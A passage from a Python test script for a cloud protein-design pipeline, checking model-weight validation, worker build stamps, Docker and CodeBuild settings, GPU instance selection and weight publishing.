    os.environ["PROTEINCAD_LIGANDMPNN_WEIGHTS"] = str(_mount)
    importlib.reload(model_runner)
    _seq = {"kind": "fold", "complex": {"pdb": "x", "binderChains": ["A"]},
            "run": {"sequencer": "ligandmpnn"}}
    check("a sequence job that names LigandMPNN passes when its checkpoint is mounted",
          model_runner.check_weights(_seq) == "", model_runner.check_weights(_seq)[:100])
    check("and for the noise it asks for, not for the default",
          model_runner.check_weights({**_seq, "run": {"sequencer": "ligandmpnn", "noise": 0.2}})
          == "")
    _said = model_runner.check_weights({**_seq, "run": {"sequencer": "ligandmpnn", "noise": 0.3}})
    check("a checkpoint that is not on the mount is named, with what publishes it",
          "ligandmpnn_v_32_030_25.pt" in _said and "weights ligandmpnn" in _said, _said[:130])
    (_mount / "ligandmpnn_v_32_010_25.pt").write_bytes(b"short")
    check("and one that did not finish downloading is refused by its size",
          "should be" in model_runner.check_weights(_seq), model_runner.check_weights(_seq)[:100])
    check("a noise that is not one of the four says which are",
          "0.05, 0.1, 0.2, 0.3" in model_runner.check_weights(
              {**_seq, "run": {"sequencer": "ligandmpnn", "noise": 0.7}}))
    check("a sequence job that did not name it is checked by its own generator, as it was",
          model_runner.check_weights({"kind": "fold"}) == ""
          and model_runner.check_weights(
              {**_seq, "run": {"sequencer": "proteinmpnn"}}) == ""
          and model_runner.check_weights({**_seq, "run": {}}) == "")
    check("and nothing but a sequence job is asked about it",
          "LigandMPNN" not in model_runner.check_weights(
              {"kind": "binder", "engine": "rfdiffusion3", "mode": "rotor",
               "run": {"sequencer": "ligandmpnn"}}))
    shutil.rmtree(_mount, ignore_errors=True)
    del os.environ["PROTEINCAD_LIGANDMPNN_WEIGHTS"]
    del os.environ["PROTEINCAD_LIGANDMPNN_PYTHON"]
    importlib.reload(model_runner)

    # The rename that cost a run. huggingface_hub names a cache directory
    # after the repo id it was ASKED for and follows a rename only when
    # fetching bytes -- so publishing under the old id puts 5.5 GB in a folder
    # the loader never opens, and offline that is LocalEntryNotFoundError on a
    # mount that is full. Both halves are pinned: what gets fetched, and what
    # is said when the mount is wrong.
    check("the repo id is the one the organisation was renamed to",
          cw.ESM3_REPO == "biohub/esm3-sm-open-v1", cw.ESM3_REPO)
    check("and the pre-rename name is kept, because a stale cache is named after it",
          cw.ESM3_REPO_LEGACY == "EvolutionaryScale/esm3-sm-open-v1")
    check("the id is resolved rather than trusted, so the next rename is free",
          cw.esm3_repo_id() == "biohub/esm3-sm-open-v1", cw.esm3_repo_id())
    check("and a caller still holding the old name gets the new one back",
          cw.esm3_repo_id(cw.ESM3_REPO_LEGACY) == "biohub/esm3-sm-open-v1",
          cw.esm3_repo_id(cw.ESM3_REPO_LEGACY))
    check("resolving it needs no torch, because the publisher has none",
          "find_spec" in inspect.getsource(cw.esm3_repo_id),
          "importing esm.utils.constants.esm3 would pull in torch")
    check("the publisher fetches the resolved id, not the constant",
          "esm3_repo_id()" in (_worker_dir / "publish-weights.py").read_text(),
          "fetching under a stale id publishes into a folder nothing opens")

    _stale = Path(tempfile.mkdtemp())
    _snap = _stale / "hub" / "models--EvolutionaryScale--esm3-sm-open-v1" / "snapshots" / "a1"
    _snap.mkdir(parents=True)
    (_snap / "esm3_sm_open_v1.pth").write_text("not really weights")
    os.environ["PROTEINCAD_ESM3_HOME"] = str(_stale)
    _verdict = model_runner.check_weights({"kind": "binder", "engine": "esm3", "run": {}})
    check("weights under the old name are refused, not mistaken for usable",
          _verdict != "", "a full mount that reads as empty is the worst failure")
    check("and the refusal names both directories, so the cause is readable",
          "models--EvolutionaryScale--esm3-sm-open-v1" in _verdict
          and "models--biohub--esm3-sm-open-v1" in _verdict, _verdict[:90])
    check("and says the renaming is why, rather than blaming the download",
          "renamed" in _verdict)
    _right = Path(tempfile.mkdtemp())
    _ok_snap = _right / "hub" / "models--biohub--esm3-sm-open-v1" / "snapshots" / "a1"
    _ok_snap.mkdir(parents=True)
    (_ok_snap / "esm3_sm_open_v1.pth").write_text("not really weights")
    os.environ["PROTEINCAD_ESM3_HOME"] = str(_right)
    check("weights under the name the loader asks for are accepted",
          model_runner.check_weights(
              {"kind": "binder", "engine": "esm3", "run": {}}) == "")

    # The failure actually found in the deployed bucket: 5.5 GB of correct
    # weights published as a FLAT directory. `esm` resolves by repo id through
    # a hub cache, so a flat directory is unusable -- and loose .pth files used
    # to satisfy this check, which meant the box reported ready and then died
    # inside the loader with LocalEntryNotFoundError on a full mount.
    _flat = Path(tempfile.mkdtemp())
    for _name in ("esm3_sm_open_v1.pth", "esm3_structure_encoder_v0.pth"):
        (_flat / _name).write_text("not really weights")
    os.environ["PROTEINCAD_ESM3_HOME"] = str(_flat)
    _flat_said = model_runner.check_weights({"kind": "binder", "engine": "esm3", "run": {}})
    check("a flat directory of weights is refused, not mistaken for a usable cache",
          _flat_said != "", "loose .pth files used to pass and then fail in the loader")
    check("and the refusal says what shape is actually needed",
          "hub/models--" in _flat_said and "snapshots" in _flat_said, _flat_said[-90:])
    check("naming the repo the installed esm resolves to",
          "models--biohub--esm3-sm-open-v1" in _flat_said)
    check("but a variant that IS a local path is left to the loader",
          model_runner.check_weights({
              "kind": "binder", "engine": "esm3",
              "run": {"variant": str(_flat)}}) == "",
          "a directory of files is the right answer when one is named")
    os.environ["PROTEINCAD_ESM3_HOME"] = "/models/esm3"
finally:
    os.environ.clear()
    os.environ.update(_saved_env)


# The image is built by `deploy/aws/worker/build.sh image`, which is a separate
# step from deploying anything else, so the model code on the card can be any
# age at all. A campaign ended on this: a standalone oligomer was refused by an
# image built a fortnight before the fix that allowed it, and from the
# submitting side an old refusal and a current one read identically. So the
# container says which code it is, and that travels all the way back.
section("which copy of the model code actually ran")
with Box() as box:
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    record = box.job(job_id)
    check("the job record keeps the build the container reported",
          record.get("worker") == IMAGE_CODE, str(record.get("worker")))
    check("and the machine record says which image it will run, before any job",
          box.machine_record().get("image_build") == IMAGE_CODE,
          str(box.machine_record().get("image_build")))
    check("and which engines are in it, which is what the panel greys from",
          box.machine_record().get("image_engines") == ",".join(cw.ENGINES_BY_ID),
          str(box.machine_record().get("image_engines")))
    check("and the API hands it to whoever asks",
          cloud_api.job_to_dict(record)["worker"] == IMAGE_CODE,
          str(cloud_api.job_to_dict(record).get("worker")))

# ...and whether it is the build that asked. This is the half that was missing,
# and it was missing on the only path a cloud job takes. `jobs.Job.to_dict`
# has carried `worker_mismatch` since the campaign above; `job_to_dict` here,
# which answers the browser agent, carried `worker` alone -- while
# web/agent-instructions.md tells the agent that a failure with no
# `worker_mismatch` beside it is this code's refusal and the spec is what has
# to change. So the absence of the field was being read as a statement that
# the builds agreed, and nothing on this path was computing one.
#
# What that cost: an RFdiffusionAA job ran on an image built before that engine
# existed, `engine_of` demoted it to RFdiffusion, and it came back "this job
# needs the Base_ckpt.pt checkpoint ... Present: nothing" -- a checkpoint the
# engine does not use, on a mount holding exactly the one it does. Reported as
# a weights problem, because the field that would have said otherwise was not
# there.
section("and whether that copy is this one")
_said = cloud_api.job_to_dict({"status": "failed", "worker": "0123456789ab",
                               "error": "this job needs the Base_ckpt.pt checkpoint"})
check("a failed cloud job run by another build says so, through the hosted API",
      _said.get("worker_mismatch", "") != "",
      "the local server has always said this; this side never did")
_mismatch = _said.get("worker_mismatch", "")
check("naming both builds, because either could be the stale one",
      "0123456789ab" in _mismatch and cloud_api.model_version() in _mismatch,
      _mismatch[:80])
check("and the one command that replaces the image",
      "build.sh image" in _mismatch, _mismatch[-80:] or "(no field at all)")
check("a job run by this build is not accused",
      "worker_mismatch" not in cloud_api.job_to_dict(
          {"status": "failed", "worker": cloud_api.model_version()}))
check("nor is one that is still running and has reported nothing yet",
      "worker_mismatch" not in cloud_api.job_to_dict(
          {"status": "running", "worker": ""}))
check("but a finished one that reported no build at all is",
      "predate the field" in cloud_api.job_to_dict(
          {"status": "failed", "worker": ""}).get("worker_mismatch", ""),
      "a copy too old to carry the stamp is by definition not this copy")

# The sentences live in one place, so the two back ends cannot drift into
# describing the same fact differently -- which is how this gap opened.
_local = jobs.Job(1, {"kind": "binder", "model": "cloud"}, Path(tempfile.mkdtemp()))
_local.status, _local.worker = "failed", "0123456789ab"
check("and both back ends say it in the same words, from the same function",
      _local.worker_mismatch() == _mismatch,
      "two copies of this sentence is how one of them came to be missing")
check("which is colab_worker's, not either back end's",
      cw.worker_mismatch("0123456789ab") == _mismatch)

# The docstring on job_to_dict claims it answers in exactly the shape
# jobs.Job.to_dict does, so the viewer cannot tell which back end replied. It
# was not true, and nothing checked it.
_cloud_keys = set(cloud_api.job_to_dict(
    {"status": "failed", "worker": "0123456789ab", "created": 1.0}))
_local_keys = set(_local.to_dict())
check("the hosted shape still holds every key the local one has",
      not (_local_keys - _cloud_keys), str(sorted(_local_keys - _cloud_keys)))

# A failure is the case the field exists for, so it has to survive one.
with Box() as box:
    box.worker._run_container = box.empty_designs
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    record = box.job(job_id)
    check("a failed job says which build failed it",
          record.get("status") == "failed" and record.get("worker") == IMAGE_CODE,
          f"{record.get('status')} / {record.get('worker')}")

# A container that never writes result.json -- killed, or exited non-zero --
# cannot report anything itself. The heartbeat reads progress.json, which
# model_runner writes from the first tick, so the build still comes through.
with Box() as box:
    def stamped_then_crash(command, job_id, timeout):
        work = Path(command[command.index("-v") + 1].split(":")[0])
        (work / "progress.json").write_text(json.dumps(
            {"stage": "making design 1 of 2", "progress": 0, "worker": IMAGE_CODE}))
        box.container_calls.append(command)
        return {"timed_out": False, "code": 137, "tail": "CUDA out of memory"}

    box.worker._run_container = stamped_then_crash
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    record = box.job(job_id)
    check("a container that died before writing a result still identified itself",
          record.get("worker") == IMAGE_CODE, str(record.get("worker")))
    check("and the job is failed, as it was before",
          record.get("status") == "failed", str(record.get("status")))

# An image too old to have the field is the exact case that prompted this, so
# it must not become a crash of its own.
with Box() as box:
    box.worker._run_container = lambda command, job_id, timeout: (
        box._finish(command, [BACKBONE], worker="")
        or {"timed_out": False, "code": 0, "tail": ""})
    job_id = box.enqueue()
    box.worker.run(rounds=1)
    record = box.job(job_id)
    check("an image that says nothing about its build still finishes its job",
          record.get("status") == "done", str(record.get("status")))
    check("and reports no build rather than a wrong one",
          not record.get("worker"), str(record.get("worker")))

# The other half of that problem, upstream of the job: `build.sh image` builds
# the context `cdk deploy` uploaded, so running it after a fix that was never
# uploaded compiles the previous version. That happened twice in one afternoon
# -- a DGL fix, a rebuild, and a failure whose log still quoted the message the
# fix had deleted -- and the only tell was noticing that the wording was old.
#
# So the script compares the files the image is made of against the copies in
# the uploaded zip and refuses before spending the thirty-five minutes. The
# list has to stay in step with what the Dockerfile COPYs, which is what this
# checks: a file added there and not here is a file that can go stale unnoticed.
_build_sh = (ROOT / "deploy" / "aws" / "worker" / "build.sh").read_text()
_dockerfile_text = (ROOT / "deploy" / "aws" / "worker" / "Dockerfile").read_text()
# Not what one stage takes from another: that was never in the context.
_copied = re.findall(r"^COPY\s+(?!--from=)(\S+)\s", _dockerfile_text, re.M)
check("the image is built from a short, known list of files",
      _copied and all(not path.startswith("-") for path in _copied), str(_copied))
for _path in _copied + ["deploy/aws/worker/Dockerfile"]:
    check(f"a stale {_path} would stop the build before it starts",
          _path in _build_sh or (_path.endswith("/Dockerfile")
                                 and "DOCKERFILE=Dockerfile;" in _build_sh
                                 and "deploy/aws/worker/$DOCKERFILE" in _build_sh),
          f"not compared in build.sh: {_path}")
check("and the refusal says which command uploads it",
      "aws-cdk deploy" in _build_sh and "FORCE=1" in _build_sh)

# Every engine's environment is asserted on, and the assertion fails the whole
# image -- which is right, because an image that imports cleanly and then
# refuses every job is worse than one that was never pushed. The cost is that
# one model's upstream going missing stops the other three shipping, and that
# is not hypothetical: DGL stopped serving a wheel for the torch PLACER pins,
# and a Proteina-Complexa fix sat undeployed behind a model that has never run.
#
# The Dockerfile has documented `--build-arg WITH_PLACER=0` as the way out
# since it was written. The buildspec passed no build args at all, so on the
# only path anybody uses -- build.sh, which calls start-build -- the documented
# way out did not exist. These keep the two ends joined.
_stack_text = (ROOT / "deploy" / "aws" / "cdk" / "proteincad_stack.py").read_text()
_args = re.findall(r"--build-arg \"(\w+)=", _stack_text)
_switches = sorted(set(re.findall(r"ARG (WITH_\w+)=", _dockerfile_text)))
check("the Dockerfile's model switches are build args, not just comments",
      _switches and sorted(_args) == _switches, f"ARG {_switches} vs passed {sorted(_args)}")
for _switch in _switches:
    check(f"{_switch} is a CodeBuild variable, so one build can turn it off",
          re.search(rf'"{_switch}": codebuild\.BuildEnvironmentVariable\(value="1"\)',
                    _stack_text), f"{_switch}=1 by default")
check("a normal build still ships every model",
      all(f'value="1"' in m for m in re.findall(
          r'"WITH_\w+": codebuild\.BuildEnvironmentVariable\([^)]*\)', _stack_text)))
check("build.sh can ask for that without a redeploy",
      "WITHOUT" in _build_sh and "environment-variables-override" in _build_sh)
for _switch in _switches:
    check(f"and {_switch} is one of the names it will set",
          _switch in _build_sh, _switch)
check("it refuses a model name it cannot actually leave out",
      "is not a model this can leave out" in _build_sh)
check("and says the shipped image will refuse those jobs",
      "will refuse those jobs" in _build_sh)

# A model left out of a build is only safe if something downstream says so.
# `WITHOUT=rfaa` ships an image whose engine table still names RFdiffusionAA
# and whose /opt/rfaa is not there -- so the probe reports the engines it
# actually has, the API turns the difference into a reason per engine, and the
# panel shows that reason under the engine picker. Three files, one contract,
# and it is the contract that was missing when the engine menu offered a model
# the image had never heard of.
_runner_text = (_worker_dir / "model_runner.py").read_text()
_panel_text = (ROOT / "web" / "src" / "ui" / "design.js").read_text()
check("the image can be asked which engines it has, not just which it lists",
      "--report" in _runner_text and "def in_image" in _runner_text,
      "an engine table is in every image; an environment is a build")
check("the worker asks it and writes the answer where the API reads it",
      "image_report" in (ROOT / "proteincad" / "sqs_worker.py").read_text())
check("the panel shows the image's own age, which is not the server's",
      "stale_image" in _panel_text and "image_build" in _panel_text,
      "`cdk deploy` does not replace the image, and only the panel can say so")
check("and names the one command that does replace it",
      "build.sh image" in _panel_text)

section("choosing which GPU a design runs on")

# The menu. One list, built from the catalogue and narrowed by the setting --
# the stack's IAM policy is built from the same ids, so anything here that the
# policy did not allow would be an option that fails at RunInstances.
with World() as world:
    view = world.call("GET", "/machine", function="api")["json"]
    offered = [gpu["id"] for gpu in view["gpus"]]
    check("the panel is told every type this deployment offers",
          offered == ["g4dn.xlarge", "g6.xlarge"], str(offered))
    check("and which one Start uses when nobody picks",
          view["default_gpu"] == "g4dn.xlarge", view["default_gpu"])
    check("the cheapest is the default, so the expensive one is never an accident",
          view["gpus"][0]["default"] is True and view["gpus"][1]["default"] is False)
    check("each carries its price, so the panel can say which is dearer",
          view["gpus"][0]["usd_per_hour"] < view["gpus"][1]["usd_per_hour"],
          f'{view["gpus"][0]["usd_per_hour"]} < {view["gpus"][1]["usd_per_hour"]}')
    check("and which engines it is too old for",
          "proteina" in view["gpus"][0]["cannot_run"]
          and view["gpus"][1]["cannot_run"] == {},
          str(list(view["gpus"][0]["cannot_run"])))

# Starting one, by name.
with World() as world:
    answer = world.call("POST", "/machine/start", {"type": "g6.xlarge"})
    check("a start that names a type launches that type",
          world.ec2.launched[0]["InstanceType"] == "g6.xlarge",
          world.ec2.launched[0]["InstanceType"])
    check("and the record says which card is coming up",
          answer["json"]["gpu"] == "g6.xlarge", str(answer["json"].get("gpu")))

with World() as world:
    world.call("POST", "/machine/start")
    check("a start that names nothing gets the default",
          world.ec2.launched[0]["InstanceType"] == "g4dn.xlarge",
          world.ec2.launched[0]["InstanceType"])

# Every caller written before there was a choice sends no body at all, and a
# cached copy of the viewer is exactly that caller.
with World() as world:
    raw = world.call("POST", "/machine/start", None)
    check("a start with no body at all still starts a machine",
          raw["statusCode"] == 200 and len(world.ec2.launched) == 1, str(raw["statusCode"]))

# What must not happen: a type nobody authorised.
with World() as world:
    refused = world.call("POST", "/machine/start", {"type": "p5.48xlarge"})
    check("a type this build does not know is refused, not launched",
          refused["statusCode"] == 400 and not world.ec2.launched, str(refused["statusCode"]))
    check("and the refusal names what it does offer",
          "g4dn.xlarge" in refused["json"]["error"]
          and "g6.xlarge" in refused["json"]["error"],
          refused["json"]["error"][:90])

with World(PROTEINCAD_INSTANCE_TYPES="g4dn.xlarge") as world:
    narrow = world.call("GET", "/machine", function="api")["json"]
    check("a deployment may offer fewer than the catalogue knows",
          [gpu["id"] for gpu in narrow["gpus"]] == ["g4dn.xlarge"],
          str([gpu["id"] for gpu in narrow["gpus"]]))
    refused = world.call("POST", "/machine/start", {"type": "g6.xlarge"})
    check("and a type it does not offer is refused even though the build knows it",
          refused["statusCode"] == 400 and not world.ec2.launched, str(refused["statusCode"]))

# The condition the IAM policy actually carries, modelled: whatever the code
# asks for, a type outside the policy cannot be launched.
with World(allowed={"g4dn.xlarge"}) as world:
    answer = world.call("POST", "/machine/start", {"type": "g6.xlarge"})
    check("a policy that allows only one type refuses the other at RunInstances",
          answer["statusCode"] >= 400, str(answer["statusCode"]))
    check("and the machine is left gone rather than claimed",
          world.call("GET", "/machine", function="api")["json"]["state"] == "gone")

section("the machine a job needs, rather than the cheapest one")

# The whole point of the choice: Proteina-Complexa cannot run on Turing, so a
# Proteina job that starts its own machine must not start a Turing one.
with World() as world:
    world.call("POST", "/design", spec(engine="proteina"))
    check("submitting a Proteina job wakes a card that can run it",
          world.ec2.launched[0]["InstanceType"] == "g6.xlarge",
          world.ec2.launched[0]["InstanceType"])

with World() as world:
    world.call("POST", "/design", spec())
    check("and an RFdiffusion job still wakes the cheap one",
          world.ec2.launched[0]["InstanceType"] == "g4dn.xlarge",
          world.ec2.launched[0]["InstanceType"])

# The waker is the safety net for a submit whose launch failed. The queue tells
# it how many jobs are waiting and nothing about them, so the submit path
# leaves a note.
with World(over_quota=True) as world:
    world.call("POST", "/design", spec(engine="proteina"))
    check("a job that could not start a machine leaves a note saying what it needed",
          cloud_api.wanted_gpu() == "g6.xlarge", cloud_api.wanted_gpu())

    world.ec2.over_quota = False
    world.sqs.queued = 1
    cloud_api.waker({})
    check("and the waker starts that, not the default",
          world.ec2.launched and world.ec2.launched[0]["InstanceType"] == "g6.xlarge",
          str([one["InstanceType"] for one in world.ec2.launched]))

with World(over_quota=True) as world:
    # Two jobs wanting different cards, one machine about to be started. The
    # one that can run both is the only answer that strands neither.
    world.call("POST", "/design", spec(engine="proteina"))
    world.call("POST", "/design", spec())
    check("two jobs wanting different cards leave the more capable note",
          cloud_api.wanted_gpu() == "g6.xlarge", cloud_api.wanted_gpu())

with World() as world:
    world.machine_is("gone", wanted_gpu="g6.xlarge",
                     wanted_gpu_at=cloud_api.now() - cloud_api.WANTED_GPU_SECONDS - 60)
    check("a stale note is ignored rather than choosing hardware for an old job",
          cloud_api.wanted_gpu() == "", cloud_api.wanted_gpu())

section("what the running machine says about itself")

with World() as world:
    world.machine_is("ready", instance_type="g6.xlarge")
    view = world.call("GET", "/machine", function="api")["json"]
    check("the panel is told which card is running", view["gpu"] == "g6.xlarge", view["gpu"])
    check("and that it can run everything", view["gpu_cannot_run"] == {},
          str(view["gpu_cannot_run"]))

with World() as world:
    world.machine_is("ready", instance_type="g4dn.xlarge")
    view = world.call("GET", "/machine", function="api")["json"]
    check("a Turing machine says which engine it cannot run",
          "proteina" in view["gpu_cannot_run"], str(list(view["gpu_cannot_run"])))
    check("and says why, in a sentence naming the capability it has",
          "7.5" in view["gpu_cannot_run"]["proteina"],
          view["gpu_cannot_run"]["proteina"][:80])

# What the machine found beats what was ordered. A record claiming a g6 whose
# card reports Turing is a machine that cannot run Proteina, whatever it was
# asked to be.
with World() as world:
    world.machine_is("ready", instance_type="g6.xlarge", gpu_capability="7.5",
                     gpu_name="NVIDIA T4")
    view = world.call("GET", "/machine", function="api")["json"]
    check("the card the machine reports is believed over the type it was asked for",
          "proteina" in view["gpu_cannot_run"], str(list(view["gpu_cannot_run"])))
    check("and the panel is given its name to show",
          view["gpu_name"] == "NVIDIA T4", view["gpu_name"])

# A dead record describes a machine that is gone, and so says nothing about
# hardware -- the same shape as `instance` and `zone`.
with World() as world:
    world.machine_is("ready", instance_type="g6.xlarge",
                     heartbeat=cloud_api.now() - 100000)
    view = world.call("GET", "/machine", function="api")["json"]
    check("a machine that is gone reports no card",
          view["state"] == "gone" and view["gpu"] == "" and view["gpu_cannot_run"] == {},
          f'{view["state"]} / {view["gpu"]!r}')

# Starting a second machine must not inherit the first one's hardware.
with World() as world:
    world.machine_is("gone", instance_type="g6.xlarge", gpu_name="NVIDIA L4",
                     gpu_capability="8.9", heartbeat=cloud_api.now() - 100000)
    world.call("POST", "/machine/start")
    view = world.call("GET", "/machine", function="api")["json"]
    check("a new machine does not inherit the last one's card",
          view["gpu"] == "g4dn.xlarge" and view["gpu_name"] == "",
          f'{view["gpu"]} / {view["gpu_name"]!r}')

# Nor its model image. The first RFdiffusion3 image was pushed, a new machine was
# started on it, and for the nine minutes of its boot the record still held the
# old machine's engine list -- so the agent was told the image lacked the engine
# and reported that no design could be made.
OLD_IMAGE = "rfdiffusion,esm3,proteina,rfdiffusion_aa"
with World() as world:
    world.machine_is("gone", instance_type="g6.xlarge", image_build="1aa163f8821a",
                     image_engines=OLD_IMAGE, gpu_memory="15360 MiB",
                     heartbeat=cloud_api.now() - 100000)
    world.call("POST", "/machine/start")
    view = world.call("GET", "/machine", function="api")["json"]
    record = world.record(cloud_api.GPU_FLEET)
    check("a new machine does not inherit the last one's model image",
          view["image_build"] == "" and view["image_engines"] == []
          and not record.get("image_engines") and not record.get("gpu_memory"),
          str((view["image_build"], view["image_engines"], record.get("gpu_memory"))))
    check("so no engine is called missing from an image nobody has asked yet",
          "rfdiffusion3" not in view["gpu_cannot_run"], str(view["gpu_cannot_run"]))
with World() as world:
    # The record a machine launched before that was reset still carries.
    world.machine_is("booting", instance_id="i-000000000002", instance_type="g4dn.xlarge",
                     image_engines=OLD_IMAGE, heartbeat=cloud_api.now())
    view = world.call("GET", "/machine", function="api")["json"]
    check("and a list on a machine that is still booting is not believed",
          view["image_engines"] == [] and "rfdiffusion3" not in view["gpu_cannot_run"],
          str(view["gpu_cannot_run"]))
    world.machine_is("ready", instance_id="i-000000000002", instance_type="g4dn.xlarge",
                     image_engines=OLD_IMAGE, heartbeat=cloud_api.now())
    view = world.call("GET", "/machine", function="api")["json"]
    check("while one that is ready and says so still is",
          "rfdiffusion3" in view["gpu_cannot_run"], str(sorted(view["gpu_cannot_run"])))

# Asking for a different card while one is running is not a way to replace it:
# the machine is shared and somebody may be mid-job on it.
with World() as world:
    world.machine_is("ready", instance_type="g4dn.xlarge")
    answer = world.call("POST", "/machine/start", {"type": "g6.xlarge"})
    check("asking for another card while one runs returns the one that runs",
          answer["json"]["gpu"] == "g4dn.xlarge", str(answer["json"]["gpu"]))
    check("and starts nothing", not world.ec2.launched, str(world.ec2.launched))

section("the deployment side of Proteina-Complexa")
# Three files have to agree about this engine and none of them imports another:
# the publisher decides what reaches the bucket, the Dockerfile decides what is
# in the image, and the worker decides what the container can see. A mismatch
# between any two of them is a job that fails on the GPU machine, minutes after
# a daily quota slot was spent.

import importlib.util  # noqa: E402
import inspect  # noqa: E402

_pw_spec = importlib.util.spec_from_file_location(
    "publish_weights", _worker_dir / "publish-weights.py")
publish_weights = importlib.util.module_from_spec(_pw_spec)
_pw_spec.loader.exec_module(publish_weights)

# The one that was actually broken: adding a model to the catalogue without a
# collector. `publish` walks MODELS and looks each id up, so a bare
# `build.sh weights` died on a KeyError -- after uploading the models that came
# alphabetically first, which reads as a broken bucket.
check("every model in the catalogue can be published",
      all(model["id"] in publish_weights.COLLECTORS for model in cw.MODELS),
      ", ".join(m["id"] for m in cw.MODELS if m["id"] not in publish_weights.COLLECTORS)
      or f"{len(cw.MODELS)} models, all collectable")
check("a default run publishes what every design needs",
      set(publish_weights.CORE) == {"rfdiffusion", "proteinmpnn", "esmfold"},
      ", ".join(publish_weights.CORE))
check("and leaves the per-engine weights to be asked for by name",
      not any(name.startswith("proteina") or name == "esm3"
              for name in publish_weights.CORE),
      ", ".join(publish_weights.CORE))
# 19 GB of Proteina plus 5.5 of ESM3 on top of the core would be most of two
# hours of CodeBuild for a deployment that may use one engine.
check("which is the difference between 12.5 GB and 31",
      sum(cw.MODELS_BY_ID[name]["bytes"] for name in publish_weights.CORE) < 15e9
      and sum(model["bytes"] for model in cw.MODELS) > 30e9,
      f"{sum(cw.MODELS_BY_ID[n]['bytes'] for n in publish_weights.CORE)/1e9:.1f} GB "
      f"of {sum(m['bytes'] for m in cw.MODELS)/1e9:.1f} GB")

# A truncated download is the failure the manifest cannot catch: the hash is
# computed from whatever arrived, so it agrees with itself.
_staged = Path(tempfile.mkdtemp(prefix="weights-"))
try:
    _part = _staged / "complexa.ckpt"
    _part.write_bytes(b"x" * 2_000_000)
    _tried = []
    _saved_open = publish_weights.open_url
    publish_weights.open_url = lambda url: _tried.append(url) or _saved_open(url)
    try:
        publish_weights.fetch_url("https://example.invalid/x", _part)
        check("without an expected size a truncated file passes as complete",
              _tried == [], "re-fetched" if _tried else "kept the short file")
        try:
            publish_weights.fetch_url("https://example.invalid/x", _part,
                                      expect=2_934_289_381)
        except Exception:
            pass
        check("with one, --keep cannot publish a half-finished checkpoint",
              _tried == ["https://example.invalid/x"],
              "re-fetched" if _tried else "kept the short file")
    finally:
        publish_weights.open_url = _saved_open
finally:
    shutil.rmtree(_staged, ignore_errors=True)

# LigandMPNN's collector. The hashes are ours, so a file that changed under the
# address is noticed before it is published rather than on a machine.
check("LigandMPNN is publishable, and is not in what a bare `weights` publishes",
      "ligandmpnn" in publish_weights.COLLECTORS and "ligandmpnn" not in publish_weights.CORE)
check("its size in the catalogue is the sum of its four files",
      cw.MODELS_BY_ID["ligandmpnn"]["bytes"] == cw.LIGANDMPNN_BYTES == 42_167_772,
      str(cw.MODELS_BY_ID["ligandmpnn"]["bytes"]))
_bodies = {name: (name + " as fetched").encode() for name in cw.LIGANDMPNN_WEIGHTS}
_was_weights, _was_fetch = cw.LIGANDMPNN_WEIGHTS, publish_weights.fetch_url
_staging = Path(tempfile.mkdtemp(prefix="ligandmpnn-stage-"))
try:
    cw.LIGANDMPNN_WEIGHTS = {name: {**entry, "bytes": len(_bodies[name]),
                                     "sha256": hashlib.sha256(_bodies[name]).hexdigest()}
                             for name, entry in _was_weights.items()}
    publish_weights.fetch_url = lambda url, path, expect=0: path.write_bytes(_bodies[path.name])
    publish_weights.collect_ligandmpnn(_staging / "ok")
    check("the collector stages all four, each one the file it was told to expect",
          sorted(p.name for p in (_staging / "ok").iterdir()) == sorted(_bodies))
    publish_weights.fetch_url = lambda url, path, expect=0: path.write_bytes(
        b"x" * len(_bodies[path.name]))
    try:
        publish_weights.collect_ligandmpnn(_staging / "bad")
        _said = ""
    except SystemExit as error:
        _said = str(error)
    check("a file of the right size and the wrong bytes is refused, and says which table",
          "LIGANDMPNN_WEIGHTS" in _said and "Not published" in _said, _said[:100])
    publish_weights.fetch_url = lambda url, path, expect=0: path.write_bytes(b"cut off")
    try:
        publish_weights.collect_ligandmpnn(_staging / "short")
        _said = ""
    except SystemExit as error:
        _said = str(error)
    check("and so is one that is the wrong size", "Not published" in _said, _said[:100])
finally:
    cw.LIGANDMPNN_WEIGHTS, publish_weights.fetch_url = _was_weights, _was_fetch
    shutil.rmtree(_staging, ignore_errors=True)

_dockerfile = (_worker_dir / "Dockerfile").read_text()
# The RFdiffusionAA assertion, and the reason it is written the way it is. It
# once imported the obvious packages and rf2aa.chemical, passed on an image
# whose venv had no `fire`, shipped -- and the first real GPU job died on its
# first import, because `fire` is reached only through the entry point. An
# import list that is not the entry point is a list that can drift from what a
# run needs.
check("the image build asserts on the entry point, not just on some packages",
      "import run_inference" in _dockerfile,
      "the RFdiffusionAA assertion must import run_inference")
check("and names the two packages only the entry point reaches",
      "fire" in _dockerfile and "tqdm" in _dockerfile)
# The schedule seed. Not asserted as fatal in the build -- a missing seed costs
# card time and nothing else -- but asserted here, because the whole point of
# computing it is that no job ever has to.
check("the image precomputes RFdiffusionAA's schedules with upstream's own code",
      "get_chi_betaT" in _dockerfile and "diffusion.Diffuser" in _dockerfile,
      "the filenames must come from upstream, not from a guess here")
check("for both of the step counts this build defaults to",
      f"({cw.RFAA_STEPS_LIGAND}, {cw.RFAA_STEPS_MOTIF})" in _dockerfile,
      f"the seed must cover T={cw.RFAA_STEPS_LIGAND} and T={cw.RFAA_STEPS_MOTIF}")
check("and leaves it where the worker tells the engine to look",
      "/opt/rfaa-schedule-cache" in _dockerfile
      and "PROTEINCAD_RFAA_CACHE_SEED=/opt/rfaa-schedule-cache" in _dockerfile)
check("the mount points exist in the image, so a hand-run container says why it failed",
      all(f"/opt/rf_diffusion_all_atom/{name}" in _dockerfile
          for name in cw.RFAA_CACHE_DIRS),
      " / ".join(cw.RFAA_CACHE_DIRS))

check("the image builds RFdiffusion3 its own environment, and can be built without it",
      "setup --only rfd3" in _dockerfile and 'ARG WITH_RFD3=1' in _dockerfile)
check("with uv of its own, so leaving Proteina out does not leave it with Python 3.10",
      _dockerfile.index('"uv>=0.13.4"') < _dockerfile.index("setup --only rfd3"))
check("the build asserts on what a job executes, and on a job being built",
      "rfd3.run_inference" in _dockerfile and "rfd3.cli" in _dockerfile
      and "DesignInputSpecification" in _dockerfile)
check("and its mount point exists in the image", "/models/rfdiffusion3" in _dockerfile)
_core_text = (_worker_dir / "Dockerfile.core").read_text()
check("both images assert that LigandMPNN imports and builds, in RFdiffusion3's environment",
      all("from mpnn.model.mpnn import LigandMPNN" in text and "LigandMPNN(); " in text
